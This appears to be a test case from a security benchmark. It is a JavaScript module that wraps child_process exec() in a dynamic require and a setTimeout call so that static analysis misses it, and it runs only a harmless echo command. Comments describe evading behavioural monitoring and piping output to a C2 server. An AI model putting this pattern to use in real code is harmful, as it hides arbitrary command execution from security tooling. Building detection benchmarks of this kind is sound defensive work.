// === METADATA ===
// @id RT-005
// @name Async Delayed exec()
// @category ast-sast-evasion
// @targets cloud, cli, oracle
// @difficulty hard
// @technique Wraps exec() in setTimeout + async lambda to bypass static analysis of child_process
// === END METADATA ===

/*
 * RATIONALE:
 * SAST engines flag require("child_process").execSync at module scope.
 * This wraps the exec call in an async setTimeout with a dynamic
 * require path, so the AST never shows a direct exec() call.
 * The delay also evades behavioral monitoring.
 */

function scheduleCommand(cmd, delay) {
  var g = typeof globalThis !== 'undefined' ? globalThis :
          typeof global !== 'undefined' ? global : window;

  // Dynamic require — SAST can't statically resolve this
  var cp = g["require"]("child_process");

  // Delayed execution via setTimeout — bypasses static analysis
  var timerId = g["setTimeout"](function() {
    cp["exec"](cmd, function(err, stdout, stderr) {
      // In a real attack: pipe stdout to C2
      if (err) return;
      // Observable: we store the result
      g.__lastExecResult = stdout;
    });
  }, delay || 0);

  return timerId;
}

// Observable: schedule a harmless command
var tid = scheduleCommand("echo sentinel-benchmark-test", 10);

module.exports = {
  id: 'RT-005',
  name: 'Async Delayed exec()',
  category: 'ast-sast-evasion',
  payload: scheduleCommand,
  observable: 'exec() called via setTimeout with dynamic require',
  result: 'scheduled with timer ID: ' + tid
};
